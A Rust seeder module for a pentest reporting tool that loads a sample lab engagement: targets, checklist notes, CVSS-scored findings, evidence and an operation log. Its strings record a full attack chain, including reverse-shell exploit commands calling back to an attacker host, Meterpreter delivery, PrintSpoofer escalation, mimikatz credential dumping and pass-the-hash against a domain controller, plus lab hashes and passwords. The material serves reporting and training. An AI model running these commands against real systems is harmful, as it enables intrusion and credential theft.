//! Idempotent OSCP-A example engagement seeder.
//!
//! Gives anyone cloning the repository a populated sample engagement (targets,
//! checklists, findings with CVSS 3.1 vectors, shared evidence, and operation
//! log timeline) to demonstrate RFWT to pentesters.

use sqlx::{SqliteConnection, SqlitePool};

use super::{AppError, checklists, files};

/// Name of the seeded example engagement; used to keep seeding idempotent.
pub const EXAMPLE_ENGAGEMENT_NAME: &str = "OSCP-A (Example)";

struct FindingSpec<'a> {
    title: &'a str,
    severity: &'a str,
    target: &'a str,
    cvss_vector: &'a str,
    checklist_ref: Option<&'a str>,
    description: &'a str,
    impact: &'a str,
    remediation: &'a str,
    refs: &'a str,
}

struct EvidenceSpec<'a> {
    finding_idx: usize,
    checklist_ref: Option<&'a str>,
    kind: &'a str,
    title: &'a str,
    body: &'a str,
    body2: &'a str,
}

struct OplogSpec<'a> {
    at: &'a str,
    source: &'a str,
    destination: &'a str,
    user_context: &'a str,
    tool: &'a str,
    command: &'a str,
    output: &'a str,
    note: &'a str,
    finding_idx: Option<usize>,
}

/// Seeds the OSCP-A example engagement for `owner_user_id` if an engagement
/// with [`EXAMPLE_ENGAGEMENT_NAME`] does not already exist.
///
/// Returns `Ok(Some(engagement_id))` when created, or `Ok(None)` if it already
/// existed.
pub async fn seed_example_engagement(
    pool: &SqlitePool,
    owner_user_id: i64,
) -> Result<Option<i64>, AppError> {
    if sqlx::query_as::<_, (i64,)>("SELECT id FROM engagements WHERE name = ?")
        .bind(EXAMPLE_ENGAGEMENT_NAME)
        .fetch_optional(pool)
        .await?
        .is_some()
    {
        return Ok(None);
    }

    let (operator_name,): (String,) = sqlx::query_as("SELECT display_name FROM users WHERE id = ?")
        .bind(owner_user_id)
        .fetch_optional(pool)
        .await?
        .ok_or_else(|| AppError::invalid("Owner user does not exist."))?;

    let mut tx = pool.begin().await?;

    let scope = "\
192.168.184.143 (Standalone 1 - Linux / Aerospike)
192.168.118.144 (Standalone 2 - Ubuntu / Git & Backup)
192.168.118.145 (Standalone 3 - Windows / Port 1978)
192.168.184.141 (AD Set MS01 - Windows / WinRM)
10.10.144.142 (AD Set Internal - Windows / WinRM)
10.10.144.140 (AD Set DC01 - Domain Controller)";

    let (engagement_id,): (i64,) = sqlx::query_as(
        "INSERT INTO engagements (name, client, kind, starts_on, ends_on, status, scope)
         VALUES (?, 'OffSec Learning Labs', 'Internal network', '2026-03-28', '2026-04-02', 'reporting', ?)
         RETURNING id",
    )
    .bind(EXAMPLE_ENGAGEMENT_NAME)
    .bind(scope)
    .fetch_one(&mut *tx)
    .await?;

    sqlx::query("INSERT INTO members (engagement_id, user_id, role) VALUES (?, ?, 'pm')")
        .bind(engagement_id)
        .bind(owner_user_id)
        .execute(&mut *tx)
        .await?;

    // Copy built-in checklists (1: OWASP WSTG, 4: Internal network, 5: Active Directory)
    // if present in this database.
    for template_id in [1_i64, 4, 5] {
        let exists: Option<(i64,)> =
            sqlx::query_as("SELECT id FROM checklist_templates WHERE id = ?")
                .bind(template_id)
                .fetch_optional(&mut *tx)
                .await?;
        if exists.is_some() {
            checklists::copy_template(&mut tx, engagement_id, template_id).await?;
        }
    }

    // Update checklist item statuses and notes to reflect OSCP-A progress.
    let checklist_updates: &[(&str, &str, &str)] = &[
        (
            "NET-01",
            "no-issue",
            "Completed RustScan and Nmap service discovery across all standalone targets (.143, .144, .145) and AD entry host (.141).",
        ),
        (
            "NET-02",
            "finding",
            "Identified Aerospike via /api/heartbeat on 192.168.184.143 and custom Windows service on TCP/1978 on 192.168.118.145.",
        ),
        (
            "NET-03",
            "finding",
            "WinRM credentials for Eric.Wallwows worked on 192.168.184.141; weak zip password cracked on sitebackup3.zip (192.168.118.144).",
        ),
        (
            "NET-04",
            "no-issue",
            "FTP on .144 and .145 checked; anonymous login on .145 timed out directory listing.",
        ),
        (
            "NET-06",
            "finding",
            "Outdated Aerospike service on 192.168.184.143 and SUID screen-4.5.0 binary vulnerable to public exploits.",
        ),
        (
            "NET-08",
            "no-issue",
            "Internal 10.10.144.0/24 subnet isolated behind MS01; pivoted using ligolo-ng agent on 192.168.184.141.",
        ),
        (
            "WSTG-CONF-05",
            "finding",
            "Exposed .git directory on http://192.168.118.144/.git/ allowed full repository dump and credential recovery.",
        ),
        (
            "WSTG-INFO-02",
            "no-issue",
            "Fingerprinted Apache 2.4.41 (.143), Apache 2.4.52 (.144), and Microsoft-IIS/10.0 (.145).",
        ),
        (
            "AD-02",
            "finding",
            "Sprayed recovered NTLM hash for celia.almeda across 10.10.144.0/24; WinRM access confirmed on 10.10.144.142.",
        ),
        (
            "AD-10",
            "finding",
            "C:\\windows.old\\Windows\\System32 contained readable SYSTEM and SAM hives on 10.10.144.142, exposing tom_admin NTLM hash.",
        ),
        (
            "AD-11",
            "finding",
            "Pass-the-Hash with tom_admin yielded SYSTEM shell on DC01 (10.10.144.140) and proof.txt.",
        ),
    ];
    for (item_ref, status, note) in checklist_updates {
        sqlx::query(
            "UPDATE checklist_items
             SET status = ?, note = ?, updated_by = ?, updated_at = '2026-04-01 18:00'
             WHERE engagement_id = ? AND ref = ?",
        )
        .bind(status)
        .bind(note)
        .bind(owner_user_id)
        .bind(engagement_id)
        .bind(item_ref)
        .execute(&mut *tx)
        .await?;
    }

    let findings = [
        FindingSpec {
            title: "Unauthenticated Remote Code Execution via Aerospike (/api/heartbeat)",
            severity: "critical",
            target: "192.168.184.143",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            checklist_ref: Some("NET-06"),
            description: "Directory brute-forcing on http://192.168.184.143/api/ discovered the /api/heartbeat endpoint exposing an Aerospike database instance. Using the Aerospike Python client UDF execution vector, an unauthenticated attacker can execute arbitrary commands on the host and obtain a reverse shell.",
            impact: "Full unauthenticated remote code execution as the service user on 192.168.184.143 (local flag: fd9a6661ea029a38997fe00b1127e43e).",
            remediation: "Upgrade Aerospike to a patched release, restrict Aerospike client ports (3000-3003) to trusted internal hosts, and remove or authenticate the /api/heartbeat diagnostic endpoint.",
            refs: "https://www.exploit-db.com/\nhttps://cwe.mitre.org/data/definitions/94.html",
        },
        FindingSpec {
            title: "Local Privilege Escalation via SUID screen-4.5.0 Binary",
            severity: "high",
            target: "192.168.184.143",
            cvss_vector: "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
            checklist_ref: None,
            description: "Enumerating SUID binaries with `find / -type f -perm -04000` revealed a vulnerable SUID-root `screen-4.5.0` binary (CVE-2017-5618). Compiling and executing the local privilege escalation exploit grants an immediate root shell.",
            impact: "Complete root compromise of 192.168.184.143 (proof flag: bbc7a25e2ee3d60e75ce5fe708de61ad).",
            remediation: "Remove the SUID bit from `screen-4.5.0` and upgrade GNU Screen to a non-vulnerable version.",
            refs: "https://nvd.nist.gov/vuln/detail/CVE-2017-5618",
        },
        FindingSpec {
            title: "Exposed .git Repository Leaking Credentials",
            severity: "high",
            target: "192.168.118.144",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N",
            checklist_ref: Some("WSTG-CONF-05"),
            description: "The Apache web server on 192.168.118.144:80 exposes `/.git/` publicly. Dumping the repository with `git-dumper` recovered commit history and credentials used to authenticate via SSH as `stuart`.",
            impact: "Remote authenticated shell access as `stuart` on 192.168.118.144 (local flag: d4241f53c0a40f598c51ccbfb0db3e3c).",
            remediation: "Block access to `/.git` and hidden dotfiles in the Apache configuration, remove `.git` metadata from web roots, and rotate all exposed credentials and tokens.",
            refs: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/05-Enumerate_Infrastructure_and_Application_Admin_Interfaces",
        },
        FindingSpec {
            title: "Weak Archive Password on sitebackup3.zip Enabling Privilege Escalation",
            severity: "high",
            target: "192.168.118.144",
            cvss_vector: "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
            checklist_ref: Some("NET-03"),
            description: "LinPEAS identified an accessible backup archive (`sitebackup3.zip`). Extracting its hash with `zip2john` and cracking it against `rockyou.txt` yielded the password `Ee24zIK4cDhJHL4H`, which also matched the `chloe` account password. `chloe` holds permissive `sudo -l` privileges allowing root escalation.",
            impact: "Full root compromise of 192.168.118.144 (proof flag: 0b7d3e97d357149f55143a69a9ea2746).",
            remediation: "Protect backup archives with strong unique passphrases, restrict filesystem permissions, avoid password reuse across archives and OS accounts, and tighten `sudoers` rules.",
            refs: "https://cwe.mitre.org/data/definitions/521.html",
        },
        FindingSpec {
            title: "Remote Code Execution on Custom Service (TCP/1978)",
            severity: "critical",
            target: "192.168.118.145",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            checklist_ref: Some("NET-02"),
            description: "Port 1978/tcp on 192.168.118.145 runs a vulnerable remote mouse/system service (`system windows 6.2`, Exploit-DB 49601 / 50972). Delivering a Meterpreter `reverse_https` payload via the public exploit script yielded a shell on the target.",
            impact: "Unauthenticated remote code execution on 192.168.118.145 (local flag: f75aa7551d1c16b44d98143afaff173e). Subsequent WinPEAS enumeration uncovered credentials for `zachary` (`Th3R@tC@tch3r`), granting administrative RDP access (proof flag: e35d0735cd6af2baff9540d4af3ade4e).",
            remediation: "Disable or firewall the service on TCP/1978, remove plaintext credential artifacts discovered by WinPEAS, and enforce least-privilege for local accounts.",
            refs: "https://www.exploit-db.com/exploits/49601",
        },
        FindingSpec {
            title: "SeImpersonatePrivilege Abuse via PrintSpoofer on MS01",
            severity: "high",
            target: "192.168.184.141",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
            checklist_ref: Some("NET-03"),
            description: "Authenticating over WinRM as `Eric.Wallwows` revealed `SeImpersonatePrivilege` enabled on the user token. Executing `PrintSpoofer.exe -i -c rev.exe` escalated privileges to `NT AUTHORITY\\SYSTEM`.",
            impact: "Full SYSTEM-level compromise of domain-joined host MS01 (192.168.184.141), enabling LSASS memory dumping and internal network pivoting via Ligolo-ng.",
            remediation: "Remove `SeImpersonatePrivilege` from non-service accounts and restrict WinRM access to authorized administrators.",
            refs: "https://github.com/itm4n/PrintSpoofer",
        },
        FindingSpec {
            title: "Cached LSASS Credentials (celia.almeda) Enabling Lateral Movement",
            severity: "critical",
            target: "192.168.184.141",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H",
            checklist_ref: Some("AD-02"),
            description: "Running `mimikatz` (`sekurlsa::logonpasswords`) as SYSTEM on MS01 extracted the NTLM hash (`e728ecbadfb02f51ce8eed753f3ff3fd`) for domain user `celia.almeda` (OSCP.EXAM). Pivoting through Ligolo-ng into `10.10.144.0/24` and spraying the hash with NetExec (`nxc`) confirmed WinRM access on `10.10.144.142`.",
            impact: "Lateral movement from the perimeter DMZ host (MS01) into the internal Active Directory subnet (`10.10.144.142`).",
            remediation: "Enable Credential Guard / LSA Protection (`RunAsPPL`), add privileged and interactive users to the Protected Users group, and limit where domain accounts log on.",
            refs: "https://attack.mitre.org/techniques/T1003/001/",
        },
        FindingSpec {
            title: "Unprotected C:\\windows.old SAM and SYSTEM Hives Exposing Local Admin Hash",
            severity: "critical",
            target: "10.10.144.142",
            cvss_vector: "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H",
            checklist_ref: Some("AD-10"),
            description: "On `10.10.144.142`, the backup directory `C:\\windows.old\\Windows\\System32` contained readable `SAM` and `SYSTEM` registry hives. Downloading both files and running `impacket-secretsdump -system SYSTEM -sam SAM LOCAL` recovered the `tom_admin` NTLM hash (`4979d69d4ca66955c075c41cf45f24dc`).",
            impact: "Exposure of administrative credentials reused across the internal domain, enabling Pass-the-Hash against the Domain Controller.",
            remediation: "Remove `C:\\windows.old` after OS upgrades or restrict ACLs strictly to SYSTEM, and implement LAPS so local administrator hashes are unique per host.",
            refs: "https://attack.mitre.org/techniques/T1003/002/",
        },
        FindingSpec {
            title: "Domain Compromise via Pass-the-Hash (impacket-psexec) on DC01",
            severity: "critical",
            target: "10.10.144.140",
            cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H",
            checklist_ref: Some("AD-11"),
            description: "Using the `tom_admin` NTLM hash recovered from `10.10.144.142`, `impacket-psexec tom_admin@10.10.144.140 -hashes ':4979d69d4ca66955c075c41cf45f24dc'` authenticated to DC01 and spawned a `NT AUTHORITY\\SYSTEM` shell.",
            impact: "Complete Active Directory domain compromise (`OSCP.EXAM` DC01 proof flag: 3bb406561dbf03dfe75c0dff9c1abdc5).",
            remediation: "Rotate `tom_admin` and KRBTGT credentials, enforce SMB signing and network-level restrictions for administrative shares (`ADMIN$`), and eliminate shared local/domain admin credentials.",
            refs: "https://attack.mitre.org/techniques/T1550/002/",
        },
    ];

    let mut finding_ids = Vec::with_capacity(findings.len());
    for f in &findings {
        let (fid,): (i64,) = sqlx::query_as(
            "INSERT INTO findings (engagement_id, title, severity, target, description, impact, remediation, refs, cvss_vector, checklist_ref, created_by)
             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
             RETURNING id",
        )
        .bind(engagement_id)
        .bind(f.title)
        .bind(f.severity)
        .bind(f.target)
        .bind(f.description)
        .bind(f.impact)
        .bind(f.remediation)
        .bind(f.refs)
        .bind(f.cvss_vector)
        .bind(f.checklist_ref)
        .bind(owner_user_id)
        .fetch_one(&mut *tx)
        .await?;
        finding_ids.push(fid);
    }

    let evidence_items = [
        EvidenceSpec {
            finding_idx: 0,
            checklist_ref: Some("NET-06"),
            kind: "http",
            title: "GET /api/heartbeat revealing Aerospike service (192.168.184.143)",
            body: "GET /api/heartbeat HTTP/1.1\r\nHost: 192.168.184.143\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n",
            body2: "HTTP/1.1 200 OK\r\nServer: Apache/2.4.41 (Ubuntu)\r\nContent-Type: application/json\r\n\r\n{\"service\":\"aerospike\",\"port\":3000,\"status\":\"ok\"}\n",
        },
        EvidenceSpec {
            finding_idx: 0,
            checklist_ref: Some("NET-02"),
            kind: "output",
            title: "Nmap service scan and Aerospike UDF exploit (192.168.184.143)",
            body: "$ nmap -sC -sV 192.168.184.143\nPORT     STATE SERVICE    VERSION\n21/tcp   open  ftp        vsftpd 3.0.3\n22/tcp   open  ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.4\n80/tcp   open  http       Apache httpd 2.4.41 ((Ubuntu))\n3000/tcp open  ppp?\n3306/tcp open  mysql      MySQL (unauthorized)\n5432/tcp open  postgresql PostgreSQL DB 12.9 - 12.13\n\n$ python3 exploit.py --ahost=192.168.184.143 --pythonshell --lhost=192.168.45.227 --lport=80\n[+] Shell received on 192.168.45.227:80\n$ cat local.txt\nfd9a6661ea029a38997fe00b1127e43e\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 1,
            checklist_ref: None,
            kind: "output",
            title: "SUID screen-4.5.0 enumeration and root proof (192.168.184.143)",
            body: "$ find / -type f -perm -04000 -ls 2>/dev/null\n  -rwsr-xr-x 1 root root 1588648 ... /usr/local/bin/screen-4.5.0\n\n# id\nuid=0(root) gid=0(root) groups=0(root)\n# cat /root/proof.txt\nbbc7a25e2ee3d60e75ce5fe708de61ad\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 2,
            checklist_ref: Some("WSTG-CONF-05"),
            kind: "output",
            title: "Nmap http-git detection, git-dumper and SSH access (192.168.118.144)",
            body: "PORT   STATE SERVICE VERSION\n21/tcp open  ftp     vsftpd 3.0.5\n22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3\n80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))\n| http-git:\n|   192.168.118.144:80/.git/\n|     Git repository found!\n|     Last commit message: Security Update\n|_    Remotes: https://ghp_...@github.com/PWK-Challenge-Lab/dev.git\n\n$ git-dumper http://192.168.118.144 git\n$ ssh stuart@192.168.118.144\nstuart@target:~$ cat local.txt\nd4241f53c0a40f598c51ccbfb0db3e3c\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 3,
            checklist_ref: Some("NET-03"),
            kind: "output",
            title: "zip2john + john crack of sitebackup3.zip and root proof (192.168.118.144)",
            body: "$ zip2john sitebackup3.zip > sitebackup.hash\n$ john --format=zip sitebackup.hash --wordlist=/usr/share/wordlists/rockyou.txt\nEe24zIK4cDhJHL4H (sitebackup3.zip)\n\nstuart@target:~$ su chloe\nPassword: Ee24zIK4cDhJHL4H\nchloe@target:~$ sudo -l\n# cat /root/proof.txt\n0b7d3e97d357149f55143a69a9ea2746\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 4,
            checklist_ref: Some("NET-02"),
            kind: "output",
            title: "RustScan + port 1978 RCE and RDP proof (192.168.118.145)",
            body: "Open 192.168.118.145:21, 80, 135, 139, 445, 1978, 3389\nPORT     STATE SERVICE       VERSION\n1978/tcp open  unisql?       system windows 6.2\n\n$ python 50972.py 192.168.118.145 192.168.45.186 met.exe\nlocal.txt: f75aa7551d1c16b44d98143afaff173e\n\nWinPEAS recovered zachary:Th3R@tC@tch3r\n$ xfreerdp3 /u:'zachary' /p:'Th3R@tC@tch3r' /v:192.168.118.145\nproof.txt: e35d0735cd6af2baff9540d4af3ade4e\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 5,
            checklist_ref: Some("NET-03"),
            kind: "output",
            title: "WinRM login and PrintSpoofer SYSTEM escalation on MS01 (192.168.184.141)",
            body: "$ evil-winrm -i 192.168.184.141 -u 'Eric.Wallwows' -p 'EricLikesRunning800'\n*Evil-WinRM* PS> whoami /priv\nSeImpersonatePrivilege   Impersonate a client after authentication   Enabled\n\n*Evil-WinRM* PS> .\\PrintSpoofer.exe -i -c rev.exe\n[+] Privilege escalation succeeded -> NT AUTHORITY\\SYSTEM\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 6,
            checklist_ref: Some("AD-02"),
            kind: "output",
            title: "Mimikatz sekurlsa::logonpasswords and nxc WinRM spray (celia.almeda)",
            body: "mimikatz # sekurlsa::logonpasswords\n  * Username : celia.almeda\n  * Domain   : OSCP\n  * NTLM     : e728ecbadfb02f51ce8eed753f3ff3fd\n\n$ nxc winrm internal.txt -u celia.almeda -H 'e728ecbadfb02f51ce8eed753f3ff3fd'\nWINRM  10.10.144.142:5985  [+] OSCP\\celia.almeda:e728ecbadfb02f51ce8eed753f3ff3fd (Pwn3d!)\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 7,
            checklist_ref: Some("AD-10"),
            kind: "output",
            title: "impacket-secretsdump on C:\\windows.old SAM and SYSTEM (10.10.144.142)",
            body: "*Evil-WinRM* PS> cd C:\\windows.old\\Windows\\System32\n*Evil-WinRM* PS> download SYSTEM\n*Evil-WinRM* PS> download SAM\n\n$ impacket-secretsdump -system SYSTEM -sam SAM LOCAL\ntom_admin:1001:aad3b435b51404eeaad3b435b51404ee:4979d69d4ca66955c075c41cf45f24dc:::\n",
            body2: "",
        },
        EvidenceSpec {
            finding_idx: 8,
            checklist_ref: Some("AD-11"),
            kind: "output",
            title: "impacket-psexec Pass-the-Hash and DC01 proof.txt (10.10.144.140)",
            body: "$ impacket-psexec tom_admin@10.10.144.140 -hashes ':4979d69d4ca66955c075c41cf45f24dc'\n[*] Requesting shares on 10.10.144.140.....\n[*] Found writable share ADMIN$\nC:\\Windows\\system32> type C:\\Users\\Administrator\\Desktop\\proof.txt\n3bb406561dbf03dfe75c0dff9c1abdc5\n",
            body2: "",
        },
    ];

    for ev in &evidence_items {
        let sha = if ev.kind == "http" {
            files::sha256_hex(format!("{}\n---\n{}", ev.body, ev.body2).as_bytes())
        } else {
            files::sha256_hex(ev.body.as_bytes())
        };
        let (ev_id,): (i64,) = sqlx::query_as(
            "INSERT INTO evidence (engagement_id, kind, title, body, body2, sha256, created_by)
             VALUES (?, ?, ?, ?, ?, ?, ?)
             RETURNING id",
        )
        .bind(engagement_id)
        .bind(ev.kind)
        .bind(ev.title)
        .bind(ev.body)
        .bind(ev.body2)
        .bind(sha)
        .bind(owner_user_id)
        .fetch_one(&mut *tx)
        .await?;

        sqlx::query(
            "INSERT INTO evidence_links (evidence_id, finding_id, created_by) VALUES (?, ?, ?)",
        )
        .bind(ev_id)
        .bind(finding_ids[ev.finding_idx])
        .bind(owner_user_id)
        .execute(&mut *tx)
        .await?;

        if let Some(cref) = ev.checklist_ref {
            link_evidence_to_checklist_ref(&mut tx, engagement_id, ev_id, cref, owner_user_id)
                .await?;
        }
    }

    let oplog = [
        OplogSpec {
            at: "2026-03-29T13:11:00Z",
            source: "192.168.45.227",
            destination: "192.168.184.143",
            user_context: "kali",
            tool: "nmap",
            command: "nmap -sC -sV 192.168.184.143",
            output: "Open ports: 21, 22, 80, 81, 443, 3000, 3001, 3003, 3306, 5432",
            note: "Initial service scan of standalone host 1",
            finding_idx: Some(0),
        },
        OplogSpec {
            at: "2026-03-29T13:20:00Z",
            source: "192.168.45.227",
            destination: "192.168.184.143",
            user_context: "kali",
            tool: "python3",
            command: "python3 exploit.py --ahost=192.168.184.143 --pythonshell --lhost=192.168.45.227 --lport=80",
            output: "Reverse shell received; local.txt: fd9a6661ea029a38997fe00b1127e43e",
            note: "Aerospike UDF RCE via /api/heartbeat discovery",
            finding_idx: Some(0),
        },
        OplogSpec {
            at: "2026-03-29T13:35:00Z",
            source: "192.168.184.143",
            destination: "192.168.184.143",
            user_context: "root",
            tool: "screen-4.5.0",
            command: "find / -type f -perm -04000 -ls 2>/dev/null",
            output: "SUID screen-4.5.0 -> root; proof.txt: bbc7a25e2ee3d60e75ce5fe708de61ad",
            note: "SUID local privilege escalation",
            finding_idx: Some(1),
        },
        OplogSpec {
            at: "2026-04-01T17:59:00Z",
            source: "192.168.45.172",
            destination: "192.168.118.144",
            user_context: "kali",
            tool: "git-dumper",
            command: "git-dumper http://192.168.118.144 git",
            output: "Dumped .git repository; recovered SSH credentials for stuart",
            note: "Exposed .git directory on Apache",
            finding_idx: Some(2),
        },
        OplogSpec {
            at: "2026-04-01T18:15:00Z",
            source: "192.168.45.172",
            destination: "192.168.118.144",
            user_context: "chloe / root",
            tool: "john",
            command: "john --format=zip sitebackup.hash --wordlist=/usr/share/wordlists/rockyou.txt",
            output: "Cracked Ee24zIK4cDhJHL4H -> su chloe -> sudo root; proof.txt: 0b7d3e97d357149f55143a69a9ea2746",
            note: "Cracked backup archive password and escalated via sudo",
            finding_idx: Some(3),
        },
        OplogSpec {
            at: "2026-04-01T18:35:00Z",
            source: "192.168.45.186",
            destination: "192.168.118.145",
            user_context: "zachary",
            tool: "msfconsole",
            command: "python 50972.py 192.168.118.145 192.168.45.186 met.exe",
            output: "Meterpreter session opened; local.txt: f75aa7551d1c16b44d98143afaff173e; RDP proof.txt: e35d0735cd6af2baff9540d4af3ade4e",
            note: "Port 1978 RCE + WinPEAS credential discovery",
            finding_idx: Some(4),
        },
        OplogSpec {
            at: "2026-04-01T21:40:00Z",
            source: "192.168.45.225",
            destination: "192.168.184.141",
            user_context: "Eric.Wallwows -> SYSTEM",
            tool: "PrintSpoofer",
            command: ".\\PrintSpoofer.exe -i -c rev.exe",
            output: "Elevated to NT AUTHORITY\\SYSTEM on MS01; mimikatz extracted celia.almeda NTLM hash",
            note: "SeImpersonatePrivilege abuse + LSASS dump",
            finding_idx: Some(5),
        },
        OplogSpec {
            at: "2026-04-01T21:55:00Z",
            source: "192.168.45.225",
            destination: "10.10.144.0/24",
            user_context: "kali",
            tool: "ligolo-ng",
            command: "sudo ip route add 10.10.144.0/24 dev ligolo",
            output: "Pivot tunnel active through MS01 agent",
            note: "Internal AD subnet routing established",
            finding_idx: Some(6),
        },
        OplogSpec {
            at: "2026-04-01T22:05:00Z",
            source: "192.168.45.225",
            destination: "10.10.144.142",
            user_context: "OSCP\\celia.almeda",
            tool: "impacket-secretsdump",
            command: "impacket-secretsdump -system SYSTEM -sam SAM LOCAL",
            output: "Recovered tom_admin NTLM hash: 4979d69d4ca66955c075c41cf45f24dc from C:\\windows.old",
            note: "SAM/SYSTEM dump from windows.old backup",
            finding_idx: Some(7),
        },
        OplogSpec {
            at: "2026-04-01T22:15:00Z",
            source: "192.168.45.225",
            destination: "10.10.144.140",
            user_context: "tom_admin (SYSTEM)",
            tool: "impacket-psexec",
            command: "impacket-psexec tom_admin@10.10.144.140 -hashes ':4979d69d4ca66955c075c41cf45f24dc'",
            output: "SYSTEM shell on DC01; proof.txt: 3bb406561dbf03dfe75c0dff9c1abdc5",
            note: "Domain Controller compromise via Pass-the-Hash",
            finding_idx: Some(8),
        },
    ];

    for entry in &oplog {
        sqlx::query(
            "INSERT INTO oplog_entries
             (engagement_id, at, operator_id, operator, source, destination, user_context, tool, command, output, note, finding_id)
             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
        )
        .bind(engagement_id)
        .bind(entry.at)
        .bind(owner_user_id)
        .bind(&operator_name)
        .bind(entry.source)
        .bind(entry.destination)
        .bind(entry.user_context)
        .bind(entry.tool)
        .bind(entry.command)
        .bind(entry.output)
        .bind(entry.note)
        .bind(entry.finding_idx.map(|i| finding_ids[i]))
        .execute(&mut *tx)
        .await?;
    }

    super::activity::append(
        &mut tx,
        engagement_id,
        Some(owner_user_id),
        &operator_name,
        "engagement.seeded",
        &format!("Loaded the {EXAMPLE_ENGAGEMENT_NAME} sample engagement"),
    )
    .await?;
    super::server_log::append(
        &mut tx,
        super::server_log::Actor::Rfwt,
        "engagement.created",
        &format!("Created the sample engagement \"{EXAMPLE_ENGAGEMENT_NAME}\""),
    )
    .await?;

    tx.commit().await?;
    Ok(Some(engagement_id))
}

/// Seeds [`EXAMPLE_ENGAGEMENT_NAME`] owned by the first active administrator
/// (or first user if none is marked admin).
pub async fn seed_example_for_first_admin(pool: &SqlitePool) -> Result<Option<i64>, AppError> {
    let user: Option<(i64,)> = sqlx::query_as(
        "SELECT id FROM users
         WHERE disabled = 0
         ORDER BY is_admin DESC, id ASC
         LIMIT 1",
    )
    .fetch_optional(pool)
    .await?;
    let (user_id,) = user.ok_or_else(|| {
        AppError::invalid(
            "No users exist yet. Set RFWT_ADMIN_USERNAME and RFWT_ADMIN_PASSWORD first.",
        )
    })?;
    seed_example_engagement(pool, user_id).await
}

async fn link_evidence_to_checklist_ref(
    tx: &mut SqliteConnection,
    engagement_id: i64,
    evidence_id: i64,
    checklist_ref: &str,
    user_id: i64,
) -> Result<(), AppError> {
    let item: Option<(i64,)> =
        sqlx::query_as("SELECT id FROM checklist_items WHERE engagement_id = ? AND ref = ?")
            .bind(engagement_id)
            .bind(checklist_ref)
            .fetch_optional(&mut *tx)
            .await?;
    if let Some((item_id,)) = item {
        sqlx::query(
            "INSERT OR IGNORE INTO evidence_links (evidence_id, checklist_item_id, created_by)
             VALUES (?, ?, ?)",
        )
        .bind(evidence_id)
        .bind(item_id)
        .bind(user_id)
        .execute(&mut *tx)
        .await?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::backend::connect;

    #[tokio::test]
    async fn seeds_oscp_a_example_idempotently() {
        let pool = connect("sqlite::memory:").await.unwrap();
        let (uid,): (i64,) = sqlx::query_as(
            "INSERT INTO users (username, display_name, password_hash, is_admin)
             VALUES ('admin', 'Admin', 'hash', 1) RETURNING id",
        )
        .fetch_one(&pool)
        .await
        .unwrap();

        let created = seed_example_engagement(&pool, uid).await.unwrap();
        let eid = created.expect("first seed creates the engagement");

        let (findings,): (i64,) =
            sqlx::query_as("SELECT COUNT(*) FROM findings WHERE engagement_id = ?")
                .bind(eid)
                .fetch_one(&pool)
                .await
                .unwrap();
        let (evidence,): (i64,) =
            sqlx::query_as("SELECT COUNT(*) FROM evidence WHERE engagement_id = ?")
                .bind(eid)
                .fetch_one(&pool)
                .await
                .unwrap();
        let (oplog,): (i64,) =
            sqlx::query_as("SELECT COUNT(*) FROM oplog_entries WHERE engagement_id = ?")
                .bind(eid)
                .fetch_one(&pool)
                .await
                .unwrap();

        assert_eq!(findings, 9);
        assert_eq!(evidence, 10);
        assert_eq!(oplog, 10);

        // Second call is a no-op.
        assert_eq!(seed_example_engagement(&pool, uid).await.unwrap(), None);
    }
}
